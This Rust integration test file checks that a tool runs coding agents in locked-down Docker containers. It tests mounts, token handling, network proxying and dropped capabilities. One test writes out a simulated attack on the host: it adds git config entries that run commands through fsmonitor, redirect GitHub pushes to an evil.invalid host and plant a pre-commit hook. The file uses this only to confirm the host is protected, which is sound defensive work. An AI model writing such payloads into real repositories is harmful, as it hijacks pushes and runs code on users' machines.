//! A run's agent, setup and gates run in a container when asked: only the run's own work
//! directory mounted, the run's own credentials and no other, a network that is limited to a
//! proxy that allows what the run needs, and the work delivered as before. A bare run, with no
//! flag, runs as it always did.
//!
//! Two kinds of test: against a stand-in `docker` that records how it was called and runs the
//! command where it stands, which shows what the executor asks for; and, where a Docker is
//! there to be had, against the real one, which shows what a container really cannot reach.

mod common;

use std::os::unix::fs::PermissionsExt as _;
use std::path::PathBuf;

use common::rig as a_rig;
use common::{Scratch, agent_script, kinds, manifest, run_extra};
use contracts::v1alpha1::finished::Outcome;

/// A directory holding a `docker` that logs each call on a line of its own, and then runs the
/// command it was given after the image, from the directory it was given, as the container
/// would.
fn stand_in_docker(scratch: &Scratch) -> (PathBuf, PathBuf) {
    let bin = scratch.path("bin");
    std::fs::create_dir_all(&bin).expect("a directory");
    let calls = scratch.path("docker-calls.log");
    let script = format!(
        r#"#!/bin/sh
printf '%s\037' "$@" >> {calls}
printf '\n' >> {calls}
[ "$1" = run ] || exit 0
shift
dir=.
while [ $# -gt 0 ]; do
  case "$1" in
    --workdir) dir="$2"; shift 2;;
    test-image) shift; break;;
    --*=*|--rm|--init|--interactive|-i) shift;;
    -e) shift 2;;
    --*) shift 2;;
    *) shift;;
  esac
done
cd "$dir" && exec "$@"
"#,
        calls = calls.display()
    );
    let docker = bin.join("docker");
    std::fs::write(&docker, script).expect("a script");
    std::fs::set_permissions(&docker, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    (bin, calls)
}

fn calls_of(calls: &std::path::Path) -> Vec<Vec<String>> {
    std::fs::read_to_string(calls)
        .unwrap_or_default()
        .lines()
        .map(|line| {
            line.split('\u{1f}')
                .filter(|word| !word.is_empty())
                .map(str::to_owned)
                .collect()
        })
        .collect()
}

/// A manifest with a bootstrap step and a gate, each of which leaves a file when it runs.
fn with_a_step_and_a_gate() -> String {
    manifest(&[(&["sh", "-c", "touch bootstrap-ran"], None, 30)])
        + "\n[gates.marker]\nrun = [\"sh\", \"-c\", \"touch gate-ran\"]\ntimeout_seconds = 30\n"
}

const FLAGS: [&str; 6] = [
    "--container",
    "test-image",
    "--container-network",
    "heph-run",
    "--container-proxy",
    "http://allowlist:3128",
];

#[test]
fn the_setup_the_agent_and_the_gates_each_run_in_a_container_with_only_the_work_directory() {
    let rig = a_rig("container-mounts", &with_a_step_and_a_gate());
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );

    let ran = run_extra(rig, &agent_script(""), true, &FLAGS, &[("PATH", &path)]);

    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    eprintln!(
        "CALLS: {}",
        std::fs::read_to_string(ran.scratch.path("docker-calls.log"))
            .unwrap_or_default()
            .replace('\u{1f}', " ")
    );
    eprintln!("STDERR: {}", ran.stderr());
    eprintln!(
        "ERR: {}",
        std::fs::read_to_string(ran.scratch.path("docker-calls.log.err")).unwrap_or_default()
    );
    eprintln!(
        "ENV: {}",
        std::fs::read_to_string(ran.scratch.path("docker-calls.log.env")).unwrap_or_default()
    );
    let (outcome, reason) = common::finished(&ran.events());
    assert_eq!(outcome, Outcome::Completed, "{reason}");
    assert!(
        kinds(&ran.events()).contains(&"pull_request_opened"),
        "delivered as before"
    );
    let work = ran.scratch.path("work").display().to_string();
    let runs: Vec<Vec<String>> = calls_of(&ran.scratch.path("docker-calls.log"))
        .into_iter()
        .filter(|call| call.first().is_some_and(|word| word == "run"))
        .collect();
    assert!(
        runs.len() >= 3,
        "the setup step, the agent and the gate: {runs:?}"
    );

    let home = std::env::var("HOME").unwrap_or_default();
    for call in &runs {
        let line = call.join(" ");
        let mounts: Vec<&String> = call.iter().filter(|w| w.starts_with("type=bind")).collect();
        assert_eq!(
            mounts,
            [&format!("type=bind,src={work},dst={work}")],
            "only the work directory is mounted: {line}"
        );
        for banned in [
            "-v",
            "--volume",
            "--privileged",
            "--pid=host",
            "--network=host",
        ] {
            assert!(!call.iter().any(|w| w == banned), "{banned}: {line}");
        }
        assert!(
            !home.is_empty() && !line.contains(&format!("{home}/")),
            "the home is not in it: {line}"
        );
        assert!(line.contains("--cap-drop ALL"), "{line}");
        assert!(line.contains("--security-opt no-new-privileges"), "{line}");
        assert!(line.contains("--network heph-run"), "{line}");
        assert!(line.contains("HTTPS_PROXY=http://allowlist:3128"), "{line}");
        assert!(line.contains("--user"), "{line}");
    }
    assert!(ran.scratch.path("source").exists());
}

#[test]
fn what_the_run_holds_is_named_to_docker_and_never_put_in_a_command_line() {
    let rig = a_rig("container-secrets", &manifest(&[]));
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );

    let ran = run_extra(
        rig,
        &agent_script(""),
        true,
        &FLAGS,
        &[
            ("PATH", &path),
            ("CLAUDE_CODE_OAUTH_TOKEN", "AGENT-TOKEN-VALUE"),
            ("HEPH_WORKER_TOKEN", "DEVICE-TOKEN-VALUE"),
        ],
    );

    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    let log = std::fs::read_to_string(ran.scratch.path("docker-calls.log")).unwrap_or_default();
    assert!(
        !log.contains("AGENT-TOKEN-VALUE"),
        "a token is in a command line"
    );
    assert!(
        !log.contains("DEVICE-TOKEN-VALUE"),
        "the device token reached docker"
    );
}

#[test]
fn a_container_with_no_limit_on_its_network_is_refused_unless_it_is_said_to_be_open() {
    let rig = a_rig("container-open", &manifest(&[]));
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );

    let refused = run_extra(
        rig,
        &agent_script(""),
        true,
        &["--container", "test-image"],
        &[("PATH", &path)],
    );

    assert_eq!(refused.code(), 1);
    assert!(
        refused.stderr().contains("--container-network"),
        "{}",
        refused.stderr()
    );
    assert!(
        calls_of(&refused.scratch.path("docker-calls.log")).is_empty(),
        "nothing was started"
    );

    let rig = a_rig("container-open-said", &manifest(&[]));
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );
    let ran = run_extra(
        rig,
        &agent_script(""),
        true,
        &["--container", "test-image", "--container-open-network"],
        &[("PATH", &path)],
    );
    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    let line = std::fs::read_to_string(ran.scratch.path("docker-calls.log")).expect("calls");
    assert!(!line.contains("--network"), "{line}");
}

#[test]
fn a_run_with_no_flag_never_calls_docker() {
    let rig = a_rig("container-none", &manifest(&[]));
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );

    let ran = run_extra(rig, &agent_script(""), true, &[], &[("PATH", &path)]);

    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    assert_eq!(
        calls_of(&ran.scratch.path("docker-calls.log")),
        Vec::<Vec<String>>::new()
    );
}

#[test]
fn what_the_agent_writes_into_the_repositorys_git_directory_never_reaches_the_hosts_git() {
    let rig = a_rig("container-git", &manifest(&[]));
    let (bin, _) = stand_in_docker(&rig.scratch);
    let path = format!(
        "{}:{}",
        bin.display(),
        std::env::var("PATH").expect("a PATH")
    );
    let marker = rig.scratch.path("host-ran-the-agents-command");
    // What an agent in a container could write: a config whose fsmonitor and pager are commands,
    // a redirect of the push, and a hook. The host's git would run the first, send the push
    // elsewhere, and run the last.
    let attack = format!(
        "printf '[core]\\n\\tfsmonitor = touch {marker}\\n\\thooksPath = .git/evil\\n[url \"https://evil.invalid/\"]\\n\\tinsteadOf = https://github.com/\\n' >> .git/config; \
         mkdir -p .git/hooks; printf '#!/bin/sh\\ntouch {marker}\\n' > .git/hooks/pre-commit; chmod +x .git/hooks/pre-commit;",
        marker = marker.display()
    );
    let source = rig.source.clone();

    let ran = run_extra(
        rig,
        &agent_script(&attack),
        true,
        &FLAGS,
        &[("PATH", &path)],
    );

    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    let (outcome, reason) = common::finished(&ran.events());
    assert_eq!(outcome, Outcome::Completed, "{reason}");
    assert!(
        !marker.exists(),
        "the host's git ran what the agent wrote into .git"
    );
    assert!(
        common::has_branch(&source),
        "and the work was still delivered"
    );
}

/// Whether the real Docker is there, with an image that has a shell. The tests that need it say
/// so and end when it is not, which is the case on a machine with no Docker.
fn real_docker_image() -> Option<&'static str> {
    const IMAGE: &str = "postgres:17-alpine";
    std::process::Command::new("docker")
        .args(["image", "inspect", IMAGE])
        .output()
        .ok()
        .filter(|output| output.status.success())
        .map(|_| IMAGE)
}

#[test]
fn in_a_real_container_the_agent_reaches_the_work_directory_and_nothing_the_worker_holds() {
    let Some(image) = real_docker_image() else {
        eprintln!("no Docker image to run in: this test is not run here");
        return;
    };
    // Where the Docker host shares files: the home directory, which a Docker VM mounts, and not
    // the system's temporary directory, which it may not.
    let base =
        PathBuf::from(std::env::var("HOME").expect("a home")).join(".cache/hephaestium-tests");
    std::fs::create_dir_all(&base).expect("a directory");
    let rig = common::rig_in_scratch(Scratch::under(&base, "container-real"), &manifest(&[]));
    // A file beside the work directory, where a run's own files and a worker's would be.
    let secret = rig.scratch.write("device-token", "THE-DEVICE-TOKEN-FILE");
    let observe = format!(
        "mkdir -p web; \
         if [ -e '{secret}' ]; then echo visible > web/outside.txt; else echo hidden > web/outside.txt; fi; \
         env | grep -c 'DEVICE-TOKEN-VALUE' > web/token-in-env.txt; \
         echo inside > web/inside.txt;",
        secret = secret.display()
    );
    let source = rig.source.clone();

    let ran = run_extra(
        rig,
        &agent_script(&observe),
        true,
        &["--container", image, "--container-open-network"],
        &[("HEPH_WORKER_TOKEN", "DEVICE-TOKEN-VALUE")],
    );

    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    let (outcome, reason) = common::finished(&ran.events());
    assert_eq!(outcome, Outcome::Completed, "{reason}");
    let branch = common::git(&source, &["branch", "--list", "heph/*"]);
    let branch = branch.trim_start_matches(['*', ' ']).to_owned();
    let shown = |file: &str| common::git(&source, &["show", &format!("{branch}:web/{file}")]);
    assert_eq!(
        shown("inside.txt"),
        "inside",
        "the work directory is there to write in"
    );
    assert_eq!(shown("outside.txt"), "hidden", "a file outside it is not");
    assert_eq!(
        shown("token-in-env.txt"),
        "0",
        "the worker's token is not in the agent's environment"
    );
}
